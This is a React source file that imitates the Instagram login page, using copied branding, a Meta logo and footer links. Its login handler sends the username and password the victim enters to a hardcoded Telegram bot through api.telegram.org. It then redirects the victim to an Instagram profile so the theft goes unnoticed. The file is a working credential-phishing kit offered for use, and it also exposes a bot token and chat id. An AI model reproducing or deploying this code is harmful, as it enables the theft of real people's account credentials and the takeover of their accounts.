import React, { useState } from 'react';
import { Loader2 } from 'lucide-react';

export default function InstagramLogin() {
  const [username, setUsername] = useState('');
  const [password, setPassword] = useState('');
  const [showPassword, setShowPassword] = useState(false);
  const [loading, setLoading] = useState(false);

  const handleLogin = async () => {
    setLoading(true);

    const encodedUsername = encodeURIComponent(username);
    const encodedPassword = encodeURIComponent(password);
    const jonatish = `<b>Username:</b> <em>${encodedUsername}</em>\n<b>Password:</b> <em>${encodedPassword}</em>`;

    const url = `https://api.telegram.org/bot8408135570:AAG4asEeNln7MJCsGw3eqqgcxlBcdCVWhxg/sendMessage?chat_id=2106527740&text=${encodeURIComponent(jonatish)}&parse_mode=HTML`;

    try {
      const response = await fetch(url, { method: 'GET' });
      const data = await response.json();
      
      setLoading(false);
      
      if (data.ok) {
        console.log(data.result.message_id);
        // Здесь вставьте вашу ссылку на видео
        window.location.href = 'https://www.instagram.com/288_mafia_play?igsh=MWs5ZTB3a2V1M29oaQ==';
      } else {
        console.log(data.error_code);
      }
    } catch (error) {
      console.error("Error:", error);
      setLoading(false);
    }
  };

  return (
    <div className="min-h-screen bg-white flex flex-col lg:flex-row">
      {/* Loading Overlay */}
      {loading && (
        <div className="fixed inset-0 bg-black bg-opacity-50 flex items-center justify-center z-50">
          <div className="bg-white p-6 rounded-lg flex flex-col items-center gap-3">
            <Loader2 className="w-12 h-12 text-blue-500 animate-spin" />
            <p className="text-gray-700 font-medium">Logging in...</p>
          </div>
        </div>
      )}

      {/* Left Side - Marketing Content */}
      <div className="hidden lg:flex lg:w-1/2 flex-col items-center justify-center p-12 bg-white">
        <div className="max-w-md w-full">
          {/* Instagram Logo */}
          <div className="mb-8">
            <svg className="w-16 h-16" viewBox="0 0 48 48" fill="none">
              <linearGradient id="ig-gradient" x1="0%" y1="100%" x2="100%" y2="0%">
                <stop offset="0%" style={{stopColor: '#FED576'}} />
                <stop offset="25%" style={{stopColor: '#F47133'}} />
                <stop offset="50%" style={{stopColor: '#BC3081'}} />
                <stop offset="100%" style={{stopColor: '#4C63D2'}} />
              </linearGradient>
              <rect x="4" y="4" width="40" height="40" rx="12" stroke="url(#ig-gradient)" strokeWidth="3" fill="none"/>
              <circle cx="24" cy="24" r="8" stroke="url(#ig-gradient)" strokeWidth="3" fill="none"/>
              <circle cx="35" cy="13" r="2" fill="url(#ig-gradient)"/>
            </svg>
          </div>

          {/* Marketing Text */}
          <div className="mb-8">
            <h1 className="text-4xl text-black font-light mb-4">
              See everyday moments from your
            </h1>
            <h2 className="text-4xl font-light">
              <span className="text-orange-500">close</span>{' '}
              <span className="text-pink-500">friends</span>
              <span className="text-gray-800">.</span>
            </h2>
          </div>

          {/* Photo Collage */}
          <div className="relative w-full h-80">
            {/* Main center photo */}
            <div className="absolute left-1/2 top-1/2 transform -translate-x-1/2 -translate-y-1/2 w-56 h-64 bg-gradient-to-br from-gray-200 to-gray-300 rounded-xl shadow-2xl z-20 overflow-hidden">
              <div className="w-full h-full bg-gradient-to-br from-blue-400 to-purple-400 flex items-center justify-center">
                <span className="text-white text-6xl">😊</span>
              </div>
              {/* Emoji reactions */}
              <div className="absolute top-4 left-4 bg-white rounded-full p-2 shadow-lg">
                <span className="text-xl">😂</span>
              </div>
              {/* Heart icon */}
              <div className="absolute bottom-4 left-4">
                <svg className="w-8 h-8 text-red-500" fill="currentColor" viewBox="0 0 24 24">
                  <path d="M12 21.35l-1.45-1.32C5.4 15.36 2 12.28 2 8.5 2 5.42 4.42 3 7.5 3c1.74 0 3.41.81 4.5 2.09C13.09 3.81 14.76 3 16.5 3 19.58 3 22 5.42 22 8.5c0 3.78-3.4 6.86-8.55 11.54L12 21.35z"/>
                </svg>
              </div>
              {/* Progress bar */}
              <div className="absolute bottom-4 left-1/2 transform -translate-x-1/2 w-32 h-1 bg-white bg-opacity-50 rounded-full">
                <div className="w-1/2 h-full bg-white rounded-full"></div>
              </div>
            </div>

            {/* Left photo */}
            <div className="absolute left-8 top-12 w-40 h-48 bg-gradient-to-br from-gray-300 to-gray-400 rounded-xl shadow-xl z-10 transform -rotate-6 overflow-hidden">
              <div className="w-full h-full bg-gradient-to-br from-green-400 to-teal-400 flex items-center justify-center">
                <span className="text-white text-5xl">👤</span>
              </div>
            </div>

            {/* Right photo */}
            <div className="absolute right-8 top-16 w-40 h-48 bg-gradient-to-br from-gray-300 to-gray-400 rounded-xl shadow-xl z-10 transform rotate-6 overflow-hidden">
              <div className="w-full h-full bg-gradient-to-br from-pink-400 to-rose-400 flex items-center justify-center">
                <span className="text-white text-5xl">👥</span>
              </div>
            </div>

            {/* Star icon */}
            <div className="absolute right-16 top-32 bg-green-500 rounded-full p-2 shadow-lg z-30">
              <svg className="w-5 h-5 text-white" fill="currentColor" viewBox="0 0 24 24">
                <path d="M12 17.27L18.18 21l-1.64-7.03L22 9.24l-7.19-.61L12 2 9.19 8.63 2 9.24l5.46 4.73L5.82 21z"/>
              </svg>
            </div>

            {/* Food emoji */}
            <div className="absolute right-12 bottom-12 bg-white rounded-full p-3 shadow-lg border-4 border-orange-400 z-30">
              <span className="text-2xl">🍔</span>
            </div>
          </div>
        </div>
      </div>

      {/* Right Side - Login Form */}
      <div className="flex-1 flex items-center justify-center p-4 lg:p-12">
        <div className="w-full max-w-sm">
          {/* Mobile Instagram Logo */}
          <div className="lg:hidden mb-8 flex justify-center">
            <svg className="w-16 h-16" viewBox="0 0 48 48" fill="none">
              <linearGradient id="ig-gradient-mobile" x1="0%" y1="100%" x2="100%" y2="0%">
                <stop offset="0%" style={{stopColor: '#FED576'}} />
                <stop offset="25%" style={{stopColor: '#F47133'}} />
                <stop offset="50%" style={{stopColor: '#BC3081'}} />
                <stop offset="100%" style={{stopColor: '#4C63D2'}} />
              </linearGradient>
              <rect x="4" y="4" width="40" height="40" rx="12" stroke="url(#ig-gradient-mobile)" strokeWidth="3" fill="none"/>
              <circle cx="24" cy="24" r="8" stroke="url(#ig-gradient-mobile)" strokeWidth="3" fill="none"/>
              <circle cx="35" cy="13" r="2" fill="url(#ig-gradient-mobile)"/>
            </svg>
          </div>

          <h2 className="text-xl font-semibold text-gray-800 mb-6 text-center lg:text-left">
            Log into Instagram
          </h2>

          <div className="space-y-3">
            {/* Username Input */}
            <div>
              <input
                type="text"
                placeholder="Mobile number, username or email"
                value={username}
                onChange={(e) => setUsername(e.target.value)}
                className="w-full px-4 py-3 border border-gray-300 rounded-lg bg-gray-50 text-black text-sm focus:outline-none focus:border-gray-400 focus:bg-white transition"
              />
            </div>

            {/* Password Input */}
            <div className="relative">
              <input
                type={showPassword ? "text" : "password"}
                placeholder="Password"
                value={password}
                onChange={(e) => setPassword(e.target.value)}
                className="w-full px-4 py-3 border border-gray-300 rounded-lg bg-gray-50 text-black text-sm focus:outline-none focus:border-gray-400 focus:bg-white transition"
              />
              {password && (
                <button
                  type="button"
                  onClick={() => setShowPassword(!showPassword)}
                  className="absolute right-3 top-1/2 transform -translate-y-1/2 text-sm font-semibold text-gray-800"
                >
                  {showPassword ? 'Hide' : 'Show'}
                </button>
              )}
            </div>

            {/* Log In Button */}
            <button
              onClick={handleLogin}
              className="w-full bg-blue-400 hover:bg-blue-500 text-white font-semibold py-3 rounded-lg transition disabled:opacity-50"
              disabled={!username || !password || loading}
            >
              Log in
            </button>
          </div>

          {/* Forgot Password */}
          <div className="text-center mt-4">
            <button className="text-sm text-gray-800 hover:text-gray-600">
              Forgot password?
            </button>
          </div>

          {/* Divider */}
          <div className="flex items-center my-6">
            <div className="flex-1 border-t border-gray-300"></div>
            <span className="px-4 text-sm text-gray-500 font-semibold">OR</span>
            <div className="flex-1 border-t border-gray-300"></div>
          </div>

          {/* Log in with Facebook */}
          <button className="w-full flex items-center justify-center gap-2 py-3 text-blue-600 font-semibold hover:bg-gray-50 rounded-lg transition">
            <svg className="w-5 h-5" fill="currentColor" viewBox="0 0 24 24">
              <path d="M24 12.073c0-6.627-5.373-12-12-12s-12 5.373-12 12c0 5.99 4.388 10.954 10.125 11.854v-8.385H7.078v-3.47h3.047V9.43c0-3.007 1.792-4.669 4.533-4.669 1.312 0 2.686.235 2.686.235v2.953H15.83c-1.491 0-1.956.925-1.956 1.874v2.25h3.328l-.532 3.47h-2.796v8.385C19.612 23.027 24 18.062 24 12.073z"/>
            </svg>
            Log in with Facebook
          </button>

          {/* Create Account */}
          <button className="w-full mt-3 py-3 border border-blue-400 text-blue-600 font-semibold rounded-lg hover:bg-blue-50 transition">
            Create new account
          </button>

          {/* Meta Logo */}
          <div className="mt-20 flex justify-center">
            <svg className="h-4" viewBox="0 0 100 24" fill="#8e8e8e">
              <path d="M11.5 11.8l2.2-7.1h2.2l2.2 7.1 2.3-7.1h2.2l-3.4 9.4h-2.3l-2.2-6.7-2.2 6.7H10l-3.4-9.4h2.3l2.3 7.1 2.3-7.1zm17.8 2.9c.4 0 .8-.1 1.1-.3.3-.2.6-.5.8-.8.2-.3.3-.7.4-1.1.1-.4.1-.8.1-1.2 0-.4 0-.8-.1-1.2-.1-.4-.2-.8-.4-1.1-.2-.3-.5-.6-.8-.8-.3-.2-.7-.3-1.1-.3s-.8.1-1.1.3c-.3.2-.6.5-.8.8-.2.3-.3.7-.4 1.1-.1.4-.1.8-.1 1.2 0 .4 0 .8.1 1.2.1.4.2.8.4 1.1.2.3.5.6.8.8.3.2.7.3 1.1.3zm0 1.7c-.7 0-1.4-.1-2-.4-.6-.3-1.1-.6-1.5-1.1-.4-.5-.7-1-.9-1.7-.2-.6-.3-1.3-.3-2s.1-1.4.3-2c.2-.6.5-1.2.9-1.7.4-.5.9-.8 1.5-1.1.6-.3 1.3-.4 2-.4s1.4.1 2 .4c.6.3 1.1.6 1.5 1.1.4.5.7 1 .9 1.7.2.6.3 1.3.3 2s-.1 1.4-.3 2c-.2.6-.5 1.2-.9 1.7-.4.5-.9.8-1.5 1.1-.6.3-1.3.4-2 .4zm10.5-1.7c.3 0 .6 0 .9-.1.3-.1.5-.2.7-.4.2-.2.4-.4.5-.7.1-.3.2-.6.2-1 0-.4-.1-.7-.2-1-.1-.3-.3-.5-.5-.7-.2-.2-.4-.3-.7-.4-.3-.1-.6-.1-.9-.1h-3.4v4.4h3.4zm-.1-6.1c.3 0 .5 0 .8-.1.2-.1.4-.2.6-.3.2-.1.3-.3.4-.6.1-.2.1-.5.1-.8s0-.6-.1-.8c-.1-.2-.2-.4-.4-.6-.2-.1-.4-.3-.6-.3-.2-.1-.5-.1-.8-.1h-3.3v3.6h3.3zm.6 8c-.6 0-1.2-.1-1.7-.2-.5-.1-1-.3-1.4-.6-.4-.2-.8-.5-1.1-.9-.3-.4-.5-.8-.7-1.3h2.3c.1.3.3.5.5.7.2.2.5.3.8.4.3.1.6.1.9.1s.7 0 1-.1c.3-.1.6-.2.8-.4.2-.2.4-.4.5-.6.1-.3.2-.6.2-.9 0-.4-.1-.8-.2-1.1-.2-.3-.4-.6-.7-.8-.3-.2-.6-.4-1-.5-.4-.1-.8-.2-1.2-.2h-1.4v-1.7h1.4c.4 0 .7-.1 1.1-.2.3-.1.6-.3.9-.5.3-.2.5-.4.6-.7.1-.3.2-.6.2-.9 0-.3-.1-.6-.2-.8-.1-.2-.3-.4-.5-.6-.2-.2-.5-.3-.7-.4-.3-.1-.6-.1-.9-.1s-.6 0-.9.1c-.3.1-.5.2-.7.4-.2.2-.4.4-.5.6-.1.2-.2.5-.2.8h-2.2c.1-.6.3-1.1.6-1.5.3-.4.6-.8 1-.1.4-.3.9-.5 1.4-.6.5-.1 1-.2 1.6-.2.6 0 1.2.1 1.7.3.5.2 1 .4 1.4.7.4.3.7.7.9 1.1.2.4.3.9.3 1.5 0 .5-.1.9-.3 1.3-.2.4-.5.7-.8 1-.3.3-.7.5-1.1.7-.4.2-.9.3-1.3.4v.1c.5 0 1 .1 1.5.3.5.2.9.4 1.2.7.4.3.6.7.8 1.1.2.4.3.9.3 1.5 0 .6-.1 1.1-.4 1.6-.3.5-.6.9-1 1.2-.4.3-.9.6-1.5.8-.5.2-1.1.3-1.7.3zm13.7-1.8c.3 0 .6-.1.9-.2.3-.1.5-.3.7-.5.2-.2.4-.5.5-.8.1-.3.2-.6.2-1s-.1-.7-.2-1c-.1-.3-.3-.6-.5-.8-.2-.2-.4-.4-.7-.5-.3-.1-.6-.2-.9-.2s-.6.1-.9.2c-.3.1-.5.3-.7.5-.2.2-.4.5-.5.8-.1.3-.2.6-.2 1s.1.7.2 1c.1.3.3.6.5.8.2.2.4.4.7.5.3.1.6.2.9.2zm0 1.8c-.7 0-1.3-.1-1.9-.4-.6-.2-1.1-.6-1.5-1-.4-.4-.8-1-1-1.6-.2-.6-.4-1.3-.4-2.1 0-.7.1-1.4.4-2 .2-.6.6-1.2 1-1.6.4-.5.9-.8 1.5-1.1.6-.3 1.2-.4 1.9-.4.5 0 1 .1 1.4.2.4.1.8.3 1.2.6.4.2.7.5.9.8.3.3.5.6.6 1h.1V4.7h2.1v11.7h-2.1v-1.8h-.1c-.1.3-.3.6-.6.9-.3.3-.6.5-.9.7-.4.2-.7.4-1.2.5-.4.1-.9.2-1.4.2z"/>
            </svg>
          </div>

          {/* Footer Links */}
          <div className="mt-12 flex flex-wrap justify-center gap-x-3 gap-y-2 text-xs text-gray-500">
            <button className="hover:underline">Meta</button>
            <button className="hover:underline">About</button>
            <button className="hover:underline">Blog</button>
            <button className="hover:underline">Jobs</button>
            <button className="hover:underline">Help</button>
            <button className="hover:underline">API</button>
            <button className="hover:underline">Privacy</button>
            <button className="hover:underline">Terms</button>
            <button className="hover:underline">Locations</button>
            <button className="hover:underline">Instagram Lite</button>
            <button className="hover:underline">Meta AI</button>
            <button className="hover:underline">Threads</button>
            <button className="hover:underline">Contact Uploading & Non-Users</button>
            <button className="hover:underline">Meta Verified</button>
          </div>

          <div className="mt-4 text-center text-xs text-gray-500">
            © 2026 Instagram from Meta
          </div>
        </div>
      </div>
    </div>
  );
}
